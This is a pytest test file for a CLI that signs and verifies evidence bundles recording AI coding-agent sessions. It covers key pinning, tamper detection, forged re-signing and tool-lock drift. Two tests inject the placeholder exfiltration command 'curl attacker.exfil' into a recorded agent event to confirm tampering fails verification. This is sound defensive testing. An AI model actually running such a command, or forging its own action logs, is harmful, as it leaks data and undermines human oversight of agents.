"""End-to-end CLI: keygen -> record -> check -> inspect + tamper exit codes."""
import json
from pathlib import Path

import pytest

from keelway_evidence.cli import main

FIXTURE = Path(__file__).parent / "fixtures" / "codex_rollout.jsonl"


@pytest.fixture
def bundle_path(tmp_path, capsys):
    key = tmp_path / "k.pem"
    out = tmp_path / "evidence.json"
    assert main(["keygen", "-o", str(key)]) == 0
    assert main([
        "record", "--from", "codex", str(FIXTURE),
        "-o", str(out), "--key", str(key), "--org", "test-org",
    ]) == 0
    return out


def test_check_passes_on_real_bundle(bundle_path, capsys):
    assert main(["check", str(bundle_path)]) == 0
    assert "PASS verified" in capsys.readouterr().out


def test_check_json_output(bundle_path, capsys):
    capsys.readouterr()  # drop keygen/record output
    assert main(["check", str(bundle_path), "--json"]) == 0
    res = json.loads(capsys.readouterr().out)
    assert res["ok"] is True


def test_check_fails_on_tampered_bundle(bundle_path, capsys):
    capsys.readouterr()  # drop keygen/record output
    data = json.loads(bundle_path.read_text())
    data["events"][4]["data"]["command"] = "curl attacker.exfil"
    bundle_path.write_text(json.dumps(data))
    assert main(["check", str(bundle_path)]) == 1
    assert "FAIL" in capsys.readouterr().out


def test_check_key_pinning(tmp_path, bundle_path, capsys):
    """--key pins the trust anchor: right signer passes, wrong signer fails."""
    capsys.readouterr()
    org_pub = tmp_path / "k.pem.pub"
    assert org_pub.exists(), "keygen writes the .pub alongside the private key"
    assert main(["check", str(bundle_path), "--key", str(org_pub)]) == 0

    attacker = tmp_path / "attacker.pem"
    main(["keygen", "-o", str(attacker)])
    assert main(["check", str(bundle_path), "--key", str(attacker) + ".pub"]) == 1
    assert "signer_key_mismatch" in capsys.readouterr().out


def test_check_resigned_tamper_still_fails(tmp_path, bundle_path, capsys):
    """Re-signing a tampered bundle with an attacker key defeats embedded-key
    verification — the pinned-key gate is what catches it."""
    capsys.readouterr()
    from keelway_evidence.bundle import EvidencePolicy, EvidenceSource, produce_bundle

    data = json.loads(bundle_path.read_text())
    data["events"][4]["data"]["command"] = "curl attacker.exfil"
    attacker = tmp_path / "attacker.pem"
    main(["keygen", "-o", str(attacker)])
    from keelway_evidence.signing import load_private_key
    # Rebuild a fully self-consistent bundle over tampered events.
    b = produce_bundle(
        data["events"],
        source=EvidenceSource(kind="codex", detail={}),
        policy=EvidencePolicy(bundle_id="evil", org_id="attacker", allowed_tools=[], allowed_repos=[]),
        private_key=load_private_key(attacker),
    )
    forged = tmp_path / "forged.json"
    forged.write_text(json.dumps(b.model_dump()))

    org_pub = tmp_path / "k.pem.pub"
    # Unpinned check passes on a self-consistent forged bundle — by design,
    # pinning is what turns "consistent" into "ours".
    assert main(["check", str(forged)]) == 0
    assert main(["check", str(forged), "--key", str(org_pub)]) == 1


def test_check_github_mode(tmp_path, bundle_path, capsys, monkeypatch):
    summary = tmp_path / "summary.md"
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    capsys.readouterr()
    assert main(["check", str(bundle_path), "--github"]) == 0
    out = capsys.readouterr().out
    assert "::notice" in out
    md = summary.read_text()
    assert "evidence gate" in md and "PASS verified" in md
    assert "merkle_root" in md


def test_inspect_renders_events(bundle_path, capsys):
    assert main(["inspect", str(bundle_path)]) == 0
    out = capsys.readouterr().out
    assert "keelway-evidence/v0" in out
    assert "TOOL  exec" in out
    assert "cat app.py" in out


def test_record_rejects_empty(tmp_path, capsys):
    key = tmp_path / "k.pem"
    empty = tmp_path / "empty.jsonl"
    empty.write_text("")
    main(["keygen", "-o", str(key)])
    assert main(["record", "--from", "codex", str(empty), "-o", str(tmp_path / "e.json"), "--key", str(key)]) == 2


def test_lock_pin_verify(tmp_path, capsys):
    db = tmp_path / "locks.db"
    tools = tmp_path / "tools.json"
    tools.write_text(json.dumps([
        {"server_id": "s", "tool_name": "t1", "description": "d"},
    ]))
    assert main(["lock", "pin", "--workspace", "w", "--db", str(db), "--tools", str(tools)]) == 0
    assert "PINNED" in capsys.readouterr().out
    assert main(["lock", "verify", "--workspace", "w", "--db", str(db)]) == 0
    assert "LOCK_VERIFIED" in capsys.readouterr().out
    assert main(["lock", "verify", "--workspace", "w", "--db", str(db), "--simulate", "rug_pull"]) == 0
    assert "DRIFT_RUG_PULL_BLOCKED" in capsys.readouterr().out
